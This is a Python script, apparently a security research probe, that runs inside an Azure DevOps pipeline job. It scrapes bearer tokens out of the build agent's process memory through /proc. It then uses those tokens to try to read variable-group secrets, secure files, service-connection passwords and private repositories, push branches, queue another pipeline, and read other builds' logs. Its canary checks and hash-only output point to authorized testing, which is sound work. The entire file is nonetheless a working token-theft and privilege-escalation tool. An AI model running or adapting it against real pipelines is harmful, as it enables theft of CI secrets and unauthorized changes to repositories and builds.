#!/usr/bin/env python3
"""R-1-1b in-job probe. Runs inside the pipeline job on our own Microsoft-hosted VM.
Token sources tested: 'sat' = System.AccessToken env (present in same-repo builds, withheld in fork builds),
'mem' = the job's Entra token recovered from the Agent.Worker process (our own VM, our own job), 'none' = control.
For each source it runs the protected-effect matrix and prints status, ActivityId, UTC, claims and sha256 only.
Never prints a token value or a canary value: only booleans/sha256 of whether the canary was reached."""
import os, re, json, hashlib, base64, datetime, urllib.request, urllib.error
E = os.environ; MK = E.get('MARK', 'MSOBB-R11B'); C = json.loads(base64.b64decode(E['CFG']))
def out(d): print(MK + '|' + json.dumps(d), flush=True)
def now(): return datetime.datetime.utcnow().strftime('%H:%M:%SZ')
def sha(b): return hashlib.sha256(b if isinstance(b, bytes) else b.encode()).hexdigest()
def pl(t):
    try: p = t.split('.')[1]; p += '=' * (-len(p) % 4); return json.loads(base64.urlsafe_b64decode(p))
    except Exception: return None
def http(m, url, data=None, h=None, ct='application/json'):
    h = dict(h or {}); h.setdefault('Accept', 'application/json')
    if data is not None and not isinstance(data, bytes): data = json.dumps(data).encode(); h.setdefault('Content-Type', ct)
    try:
        r = urllib.request.urlopen(urllib.request.Request(url, data=data, method=m, headers=h), timeout=60); return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read()
    except Exception as e: return -1, {}, str(e).encode()
COLL = E['COLL'].rstrip('/') + '/'; P = E['PROJ']
toks = {}
sat = E.get('SYSTEM_ACCESSTOKEN', '')
if sat and not sat.startswith('$('): toks['sat'] = sat
# recover the job's own Entra token from the agent process on this VM (the R-1-1b hypothesis)
found = {}
pids = []
for p in os.listdir('/proc'):
    if p.isdigit():
        try: c = open(f'/proc/{p}/cmdline', 'rb').read().replace(b'\0', b' ').decode(errors='replace')
        except Exception: continue
        if 'Agent.Worker' in c or 'Agent.Listener' in c: pids.append(int(p))
rx = re.compile(rb'eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}')
for pid in pids:
    try:
        mem = open(f'/proc/{pid}/mem', 'rb')
        for line in open(f'/proc/{pid}/maps'):
            a, perm = line.split()[:2]
            if 'r' not in perm: continue
            s, e = (int(x, 16) for x in a.split('-'))
            if e - s > 512 * 1024 * 1024: continue
            try: mem.seek(s); buf = mem.read(e - s)
            except Exception: continue
            for m in rx.finditer(buf): found.setdefault(m.group().decode(), pid)
    except Exception as ex: out({'step': 'scrape err', 'pid': pid, 'err': str(ex)[:100]})
summ = []
for t, pid in found.items():
    c = pl(t)
    if not isinstance(c, dict): continue
    rec = {'pid': pid, 'sha256': sha(t)[:16], 'iss': c.get('iss'), 'aud': str(c.get('aud'))[:50], 'idtyp': c.get('idtyp'),
           'scp': c.get('scp'), 'roles': c.get('roles'), 'appid': c.get('appid'), 'exp': c.get('exp'), 'eqSat': t == sat}
    if c.get('iss') == 'github': rec['github'] = True; summ.append(rec); continue
    if str(c.get('aud')).startswith('499b84ac') and 'sts.windows.net' in str(c.get('iss')):
        s1, hd, tx = http('GET', COLL + '_apis/connectionData', None, {'Authorization': 'Bearer ' + t})
        au = {}
        try: au = (json.loads(tx).get('authenticatedUser') or {}); rec['identity'] = au.get('providerDisplayName'); rec['authUserId'] = au.get('id'); rec['cdStatus'] = s1
        except Exception: rec['identity'] = s1
        if s1 == 200 and au.get('id') and 'mem' not in toks: toks['mem'] = t
    summ.append(rec)
out({'step': 'T0 tokens', 'satPresent': 'sat' in toks, 'satLen': len(sat), 'agentPids': pids, 'memJwts': summ})
toks['none'] = None

def j(tx):
    try: return json.loads(tx)
    except Exception: return {}
def call(src, step, m, path, body=None, check=None, ct='application/json'):
    t = toks[src]; h = {'Authorization': 'Bearer ' + t} if t else {}
    url = path if path.startswith('http') else COLL + path
    st, hd, tx = http(m, url, body, h, ct)
    rec = {'src': src, 'step': step, 'utc': now(), 'status': st, 'aid': hd.get('ActivityId') or hd.get('x-ms-request-id')}
    try:
        if check: rec.update(check(st, tx))
    except Exception as ex: rec['chk_err'] = str(ex)[:80]
    if st >= 400 or st == 203 or st < 0: rec['body'] = tx[:200].decode(errors='replace').replace('\r', ' ').replace('\n', ' ')
    out(rec); return st, tx

for src in list(toks):
    tag = f"{src}-{MK}".lower()[:40]
    call(src, 'T1 connectionData', 'GET', '_apis/connectionData', check=lambda st, tx: {'identity': (j(tx).get('authenticatedUser') or {}).get('providerDisplayName')})
    # (a) library / service connection secrets authorized for pipeline 261
    call(src, 'A1 variable group secret', 'GET', f"{P}/_apis/distributedtask/variablegroups/{C['vg']}?api-version=7.1",
         check=lambda st, tx: {'secValNonNull': bool((((j(tx).get('variables') or {}).get('MSOBB_R11B_VGSEC')) or {}).get('value'))})
    call(src, 'A2 secure file download', 'GET', f"{P}/_apis/distributedtask/securefiles/{C['sf']}?download=true&api-version=7.1-preview.1",
         check=lambda st, tx: {'len': len(tx), 'hit': sha(tx.strip()) == C['sfcanary']})
    call(src, 'A3 generic connection details', 'GET', f"{P}/_apis/serviceendpoint/endpoints/{C['gen']}?api-version=7.1",
         check=lambda st, tx: {'pwNonNull': bool((((j(tx).get('authorization') or {}).get('parameters') or {}).get('password')))})
    call(src, 'A4 github connection details', 'GET', f"{P}/_apis/serviceendpoint/endpoints/{C['ghsc']}?api-version=7.1",
         check=lambda st, tx: {'scheme': (j(tx).get('authorization') or {}).get('scheme'), 'paramKeys': list(((j(tx).get('authorization') or {}).get('parameters') or {}).keys())})
    # (b) private Azure Repos read, same project and another project
    call(src, 'B1 private repo same project', 'GET', f"{P}/_apis/git/repositories/{C['repoPriv']}/items?path=/canary.txt&includeContent=true&api-version=7.1",
         check=lambda st, tx: {'hit': sha(str(j(tx).get('content', '')).strip()) == C['repocanary']})
    call(src, 'B2 private repo other project', 'GET', f"{C['qproj']}/_apis/git/repositories/{C['repoX']}/items?path=/canary.txt&includeContent=true&api-version=7.1",
         check=lambda st, tx: {'hit': sha(str(j(tx).get('content', '')).strip()) == C['xrepocanary']})
    # (c) writes
    st, tx = call(src, 'C0 refs main', 'GET', f"{P}/_apis/git/repositories/{C['repoPriv']}/refs?filter=heads/main&api-version=7.1")
    head = ((j(tx).get('value') or [{}])[0]).get('objectId') or C['mainCommit']
    call(src, 'C1 push branch to private repo', 'POST', f"{P}/_apis/git/repositories/{C['repoPriv']}/pushes?api-version=7.1",
         {'refUpdates': [{'name': f'refs/heads/r11b-{tag}', 'oldObjectId': '0' * 40}],
          'commits': [{'comment': 'r11b marker', 'changes': [{'changeType': 'add', 'item': {'path': f'/r11b-{tag}.txt'}, 'newContent': {'content': MK, 'contentType': 'rawtext'}}]}]},
         check=lambda st, tx: {'refUpdateResult': (j(tx).get('refUpdates') or [{}])[0].get('updateStatus', st)})
    call(src, 'C2 update build tag on another build', 'PUT', f"{P}/_apis/build/builds/{C['qbuild']}/tags/r11b-{tag}?api-version=7.1",
         check=lambda st, tx: {'tags': j(tx).get('value')})
    call(src, 'C3 queue victim pipeline 261', 'POST', f"{P}/_apis/build/builds?api-version=7.1",
         {'definition': {'id': 261}, 'sourceBranch': 'refs/heads/main'}, check=lambda st, tx: {'queuedBuild': j(tx).get('id')})
    call(src, 'C4 create work item', 'POST', f"{P}/_apis/wit/workitems/$Issue?api-version=7.1",
         [{'op': 'add', 'path': '/fields/System.Title', 'value': f'r11b {MK}'}], check=lambda st, tx: {'wiId': j(tx).get('id')}, ct='application/json-patch+json')
    # (d) read logs / artifacts of another build
    call(src, 'D1 read log of another build', 'GET', f"{P}/_apis/build/builds/{C['qbuild']}/logs/1?api-version=7.1",
         check=lambda st, tx: {'logCanaryHit': C['logcanary'] in [sha(x) for x in re.findall(r'MSOBB-R11B-[A-Za-z0-9-]{10,}', tx.decode(errors='replace'))]})
    call(src, 'D2 artifact list of another build', 'GET', f"{P}/_apis/build/builds/{C['qbuild']}/artifacts?api-version=7.1",
         check=lambda st, tx: {'artifacts': [a.get('name') for a in (j(tx).get('value') or [])]})
    # (e) GitHub app token via service-connection proxy
    st, tx = call(src, 'E1 github proxy repos list', 'POST', f"{P}/_apis/serviceendpoint/endpointproxy?endpointId={C['ghsc']}&api-version=7.1-preview.1",
         {'serviceEndpointRequest': {'dataSourceDetails': {'dataSourceName': 'repositories', 'resultSelector': 'jsonpath:$.repositories[*].full_name'}}, 'projectIds': [P]},
         check=lambda st, tx: {'result': (j(tx).get('result') or [])[:5], 'err': j(tx).get('errorMessage')})
out({'step': 'DONE', 'utc': now()})
